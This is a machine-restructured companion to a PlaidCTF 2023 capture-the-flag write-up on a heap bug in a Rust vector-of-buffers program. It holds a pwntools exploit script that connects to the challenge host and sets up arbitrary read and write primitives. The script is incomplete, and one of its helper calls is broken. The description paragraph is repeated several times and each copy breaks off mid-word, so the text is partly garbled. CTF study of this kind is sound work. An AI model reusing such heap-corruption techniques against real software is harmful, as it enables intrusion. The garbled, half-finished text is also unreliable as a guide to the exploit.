# baby heap question mark

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6822142FF2DA1D16`
> Repository: justcatthefish/ctf-writeups
> Original path: 2023-04-14-PlaidCTF2023/pwn_baby_heap/README.md
> Source: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2023-04-14-PlaidCTF2023/pwn_baby_heap/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** 2023 04 14 PlaidCTF 2023
**Difficulty:** 

## Description

In the challenge we have a simple CLI that implements a resizeable vector of buffers. Each buffer can be allocated with a specific size (option 1; maximum size is 9999), deallocated (option 2), read from (option 3), written to (option 4) and we can also quit the program. At first I looked through the binary in IDA Pro, but I quickly noticed it is written in Rust and it wasn't convenient to do it this way. I then started to brute force it by running different operations and I noticed the bug: when we create multiple buffers of a small size and then drop one of them and create one big buffer, it sometimes gets allocated before the vector allocation (the one that holds pointers). This then allows us to overwrite the sizes and pointers of the buffers. It is also worth to mention that the vector itself is in a contiguous memory region, can be reallocated and its item layout is: For some reaso

## Concept

In the challenge we have a simple CLI that implements a resizeable vector of buffers. Each buffer can be allocated with a specific size (option 1; maximum size is 9999), deallocated (option 2), read from (option 3), written to (option 4) and we can also quit the program. At first I looked through the binary in IDA Pro, but I quickly noticed it is written in Rust and it wasn't convenient to do it this way. I then started to brute force it by running different operations and I noticed the bug: when we create multiple buffers of a small size and then drop one of them and create one big buffer, it sometimes gets allocated before the vector allocation (the one that holds pointers). This then allows us to overwrite the sizes and pointers of the buffers. It is also worth to mention that the vector itself is in a contiguous memory region, can be reallocated and its item layout is: For some reaso

## Objective

Reproduce the documented solution for baby heap question mark and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- The challenge
- The challenge (command 2)

## Tools

netcat, python, pwntools, gdb, file, ida, docker

## Phases

### analysis: The challenge

In the challenge we have a simple CLI that implements a resizeable vector of buffers. Each buffer can be allocated with a specific size (option 1; maximum size is 9999), deallocated (option 2), read from (option 3), written to (option 4) and we can also quit the program. At first I looked through the binary in IDA Pro, but I quickly noticed it is written in Rust and it wasn't convenient to do it this way. I then started to brute force it by running different operations and I noticed the bug: whe

Documented artifact:
$ wine ./baby-heap-question-mark.exe

Storage: []
1. allocate
2. drop
3. read
4. write
5. quit
choice?

**Expected:** u64 size;
void* buffer_ptr;
u64 size_duplicated;

### analysis: The challenge (command 2)

In the challenge we have a simple CLI that implements a resizeable vector of buffers. Each buffer can be allocated with a specific size (option 1; maximum size is 9999), deallocated (option 2), read from (option 3), written to (option 4) and we can also quit the program. At first I looked through the binary in IDA Pro, but I quickly noticed it is written in Rust and it wasn't convenient to do it this way. I then started to brute force it by running different operations and I noticed the bug: whe

```py
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template'--host=bhqm.chal.pwni.ng''--port=1337' ./baby-heap-question-mark.exe
from pwn import *
from binascii import hexlify

# Set up pwntools for the correct architecture
context.update(arch='i386')
exe ='./baby-heap-question-mark.exe'

context.newline ='\r\n'

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR
# ./exploit.py GDB HOST=example.com PORT=4141
host = args.HOST or 'bhqm.chal.pwni.ng'
port = int(args.PORT or 1337)

def start_local(argv=[], *a, **kw):
    '''Execute the target binary locally'''
    if args.GDB:
        return gdb.debug(['wine', exe] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process(['wine', exe] + argv, *a, **kw)

def start_remote(argv=[], *a, **kw):
    '''Connect to the process on the remote host'''
    io = connect(host, port)
    if args.GDB:
        gdb.attach(io, gdbscript=gdbscript)
    return io

def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.LOCAL:
        return start_local(argv, *a, **kw)
    else:
        return start_remote(argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript ='''
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================

io = start()

if args.REMOTE and not args.HOST:
    context.newline = b'\n'
    hashcash = io.recvuntil(b'\n', drop=True)
    assert hashcash.startswith(b'hashcash -qmb24 ')
    log.warning("~-~ Solving HashCa$H ~-~")
    out = subprocess.check_output(hashcash.split(b' '))
    io.sendline(out[:-1])

def print_storage():
    s = io.recvuntil(b'Storage: ')
    print(s + io.recvuntil(b'\n'))

def alloc(size):
    assert size < 10000, "alloc fail: 10k is max alloc?"
    io.recvuntil(b'choice?')
    io.sendline(b'1')
    io.recvuntil(b'size?')
    io.sendline(str(size).encode())
    print_storage()

def drop(idx):
    io.recvuntil(b'choice?')
    io.sendline(b'2')
    io.recvuntil(b'index?')
    io.sendline(str(idx).encode())
    print_storage()

def read(idx):
    io.recvuntil(b'choice?')
    io.sendline(b'3')
    io.recvuntil(b'index?')
    io.sendline(str(idx).encode())
    io.recvuntil(b'\x1b[?25h\x1b[?25l')  # TODO/FIXME: Some crap we need to receive first
    data = io.recvuntil(context.newline, drop=True)
    #print(data)
    print_storage()
    return unhex(data)

def write(idx, data):
    io.recvuntil(b'choice?')
    io.sendline(b'4')
    io.recvuntil(b'index?')
    io.sendline(str(idx).encode())
    io.recvuntil(b'data?')
    io.send(hexlify(data) + b'\n')
    print_storage()

def quit():
    io.recvuntil(b'choice?')
    io.sendline(b'5')

def w(idx, data):
    alloc(len(data))
    write(idx, data)

for i in range(4):
    w(i, bytes([ord('A')+i])*0x20)

#drop(5)

"""
io.recvuntil(b'choice?')
io.sendline(b'4')
io.recvuntil(b'index?')
io.sendline(str('0').encode())
io.recvuntil(b'data?')
"""

x = b''
for i in range(10):
    x += p64(0xDEADCAFE+i)

x = bytearray(x)
idx=0x38
#x[idx-8:idx] = p64(0x18)
#x[idx:idx+8] = p64(0x16230)
#x[idx+8:idx+16] = p64(0x18)
#x[idx+16:idx+24] = p64(0x20)  # layout fixups...

pause()
write(0, x)

### TEST ARBWRITE HERE...
#write(0, b'aaaa')
#io.interactive()

def arbitrary_write(what, where):
    assert isinstance(what, int)
    assert isinstance(where, bytes) and len(where) == 8
    write(0, p64(what))
    write(1, where)

def arbitrary_read(what, where):
    assert isinstance(what, int)
    assert isinstance(where, bytes) and len(where) == 8
    write(0, p64(what))
    read(1, where)

"""
alloc(10)
write(0, b'b'*10)
alloc(10)
write(0, b'c'*10)
"""
io.interactive()
```

**Expected:** u64 size;
void* buffer_ptr;
u64 size_duplicated;

## Source

- Repository: `justcatthefish/ctf-writeups`
- Path: `2023-04-14-PlaidCTF2023/pwn_baby_heap/README.md`
- Commit: `a4f88dd9865412f41b1981fa88e5893db01e20cc`
- URL: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2023-04-14-PlaidCTF2023/pwn_baby_heap/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
